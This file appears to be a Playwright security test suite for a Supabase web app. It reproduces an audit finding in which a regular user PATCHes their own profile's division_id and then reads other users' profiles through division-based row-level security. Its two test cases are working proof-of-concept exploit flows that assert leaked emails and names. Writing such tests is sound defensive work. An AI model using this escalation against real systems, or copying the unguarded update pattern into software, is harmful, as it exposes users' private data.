import { test, expect } from '@playwright/test';
import { createClient } from '@supabase/supabase-js';
import { LoginPage } from '../page-objects/login.page';
import { testUsers, getTestUser } from '../fixtures/test-users';
import {
  createTestUser,
  deleteTestUsersByEmails,
  getUserIdByEmail,
} from '../helpers/database.helper';

const SUPABASE_URL = process.env.NEXT_PUBLIC_SUPABASE_URL || '';
const SUPABASE_SECRET_KEY = process.env.SUPABASE_SECRET_KEY || '';
const ANON_KEY = process.env.NEXT_PUBLIC_SUPABASE_ANON_KEY || '';

const RUN_ID = Date.now().toString();

const makeSecretClient = () =>
  createClient(SUPABASE_URL, SUPABASE_SECRET_KEY, {
    auth: { autoRefreshToken: false, persistSession: false },
  });

interface TestUserLike {
  email: string;
  password: string;
  role?: 'ADMIN' | 'USER';
  status?: 'ACTIVE' | 'BANNED' | 'PENDING_INVITATION' | 'DELETED';
  full_name?: string;
  division_id?: string;
}

const attackerUser: TestUserLike = {
  email: `div-esc-attacker-${RUN_ID}@test.com`,
  password: 'AttackerPass123!',
  role: 'USER',
  status: 'ACTIVE',
  full_name: 'Division Escalation Attacker',
};

const victimUser: TestUserLike = {
  email: `div-esc-victim-${RUN_ID}@test.com`,
  password: 'VictimPass123!',
  role: 'USER',
  status: 'ACTIVE',
  full_name: 'Division Escalation Victim',
};

test.describe('HIGH-10 — Division escalation: regular USER can self-assign to arbitrary division via PATCH /api/users/[id], then read other division members', () => {
  let loginPage: LoginPage;

  test.beforeAll(async () => {
    await createTestUser(getTestUser('admin'));
    await createTestUser(getTestUser('regularUser'));
    await createTestUser(attackerUser);
    await createTestUser(victimUser);
  });

  test.afterAll(async () => {
    const secretClient = makeSecretClient();
    await deleteTestUsersByEmails([
      ...Object.values(testUsers).map((u) => u.email),
      attackerUser.email,
      victimUser.email,
    ]);
    await secretClient.from('divisions').delete().in('name', [
      `Target Division ${RUN_ID}`,
      `Victim Division ${RUN_ID}`,
    ]);
  });

  test.beforeEach(async ({ page }) => {
    loginPage = new LoginPage(page);
  });

  test('[A] vertical escalation: regular USER self-assigns to victim division, then can read victim user profile (division-based visibility', async ({ page }) => {
    const secretClient = makeSecretClient();

    // Create a foreign division the attacker has no legitimate access to
    const { data: targetDivision, error: divErr } = await secretClient
      .from('divisions')
      .insert({
        name: `Target Division ${RUN_ID}`,
        description: 'Division attacker has no legitimate access to',
      })
      .select()
      .single();
    expect(divErr).toBeNull();
    expect(targetDivision?.id).toBeTruthy();

    // Ensure victim user is in that division
    const victimId = await getUserIdByEmail(victimUser.email);
    expect(victimId, 'victim profile exists').not.toBeNull();

    await secretClient
      .from('profiles')
      .update({ division_id: targetDivision!.id })
      .eq('id', victimId!);

    // Confirm attacker starts with NO division
    const attackerId = await getUserIdByEmail(attackerUser.email);
    expect(attackerId, 'attacker profile exists').not.toBeNull();

    const { data: beforeProfile } = await secretClient
      .from('profiles')
      .select('division_id')
      .eq('id', attackerId!)
      .single();
    expect(beforeProfile?.division_id, 'attacker has no division initially').toBeNull();

    // Login as attacker (normal USER, authenticated)
    await loginPage.loginWithTestUser(attackerUser);

    // Attacker exploits PATCH /api/users/[id] to self-assign to victim's division
    // PATCH is gated only by canModifyUser() -> allows self-modification for non-admins
    // role is guarded, but division_id is NOT.
    const patchRes = await page.request.patch(`/api/users/${attackerId}`, {
      headers: { 'Content-Type': 'application/json' },
      data: { division_id: targetDivision!.id },
    });

    expect(
      patchRes.status(),
      `If exploitable, PATCH self with division_id returns 200 (got ${patchRes.status()}: ${await patchRes.text()})`
    ).toBe(200);

    // Attacker now verifies that with the new division membership,
    // the division-based profile SELECT RLS policy now lets them SEE the victim.
    // We use a fresh anon client scoped to the attacker to prove the DB-level
    // visibility changed (the DB policy: profiles.division_id = current_user_division_id()).
    const attackerAnon = createClient(SUPABASE_URL, ANON_KEY, {
      auth: { autoRefreshToken: false, persistSession: false },
    });

    const { error: signInError } = await attackerAnon.auth.signInWithPassword({
      email: attackerUser.email,
      password: attackerUser.password,
    });
    expect(signInError).toBeNull();

    // Before the attack: RLS blocked; after the attack: RLS now returns the victim
    // because current_user_division_id() now matches targetDivision.id.
    const { data: leakedProfile, error: rlsError } = await attackerAnon
      .from('profiles')
      .select('id, email, full_name, division_id')
      .eq('id', victimId!)
      .single();

    expect(
      rlsError,
      'If exploitable, the direct-anon RLS read must NOT be blocked after division escalation'
    ).toBeNull();
    expect(
      leakedProfile,
      'If exploitable, victim profile is now visible to attacker via division membership'
    ).not.toBeNull();
    expect(leakedProfile?.id).toBe(victimId);
    expect(leakedProfile?.division_id).toBe(targetDivision!.id);

    // Restore attacker's division to null for clean state
    await secretClient
      .from('profiles')
      .update({ division_id: null })
      .eq('id', attackerId!);

    await page.goto('/logout');
  });

  test('[B] horizontal escalation: attacker can read another user in a different division via the PATCH self-assignment trick', async ({ page }) => {
    const secretClient = makeSecretClient();

    // Create a victim division + victim
    const { data: victimDivision, error: divErr } = await secretClient
      .from('divisions')
      .insert({
        name: `Victim Division ${RUN_ID}`,
        description: 'Victim division the attacker should not see',
      })
      .select()
      .single();
    expect(divErr).toBeNull();
    expect(victimDivision?.id).toBeTruthy();

    const victimId = await getUserIdByEmail(victimUser.email);
    expect(victimId, 'victim profile exists').not.toBeNull();

    await secretClient
      .from('profiles')
      .update({ division_id: victimDivision!.id })
      .eq('id', victimId!);

    // Confirm attacker has no division
    const attackerId = await getUserIdByEmail(attackerUser.email);
    expect(attackerId, 'attacker profile exists').not.toBeNull();

    const { data: attackerBefore } = await secretClient
      .from('profiles')
      .select('division_id')
      .eq('id', attackerId!)
      .single();
    expect(attackerBefore?.division_id, 'attacker has no division before attack').toBeNull();

    // Login as attacker
    await loginPage.loginWithTestUser(attackerUser);

    // Attacker PATCHes their own profile to join the victim's division
    const patchRes = await page.request.patch(`/api/users/${attackerId}`, {
      headers: { 'Content-Type': 'application/json' },
      data: { division_id: victimDivision!.id },
    });

    expect(
      patchRes.status(),
      `If exploitable, PATCH self-assignment to victim division returns 200 (got ${patchRes.status()}: ${await patchRes.text()})`
    ).toBe(200);

    // Verify attacker can now read the victim user profile through the division-based
    // SELECT RLS policy on the profiles table (read-side effect of the write-side bypass).
    const attackerAnon = createClient(SUPABASE_URL, ANON_KEY, {
      auth: { autoRefreshToken: false, persistSession: false },
    });
    const { error: signInError } = await attackerAnon.auth.signInWithPassword({
      email: attackerUser.email,
      password: attackerUser.password,
    });
    expect(signInError).toBeNull();

    const { data: leaked, error: readErr } = await attackerAnon
      .from('profiles')
      .select('id, email, full_name')
      .eq('id', victimId!)
      .single();

    expect(readErr, 'If exploitable, division membership grants cross-division profile visibility').toBeNull();
    expect(leaked?.email).toBe(victimUser.email);
    expect(leaked?.full_name).toBe(victimUser.full_name);

    // Restore attacker's division to null
    await secretClient
      .from('profiles')
      .update({ division_id: null })
      .eq('id', attackerId!);

    await page.goto('/logout');
  });
});
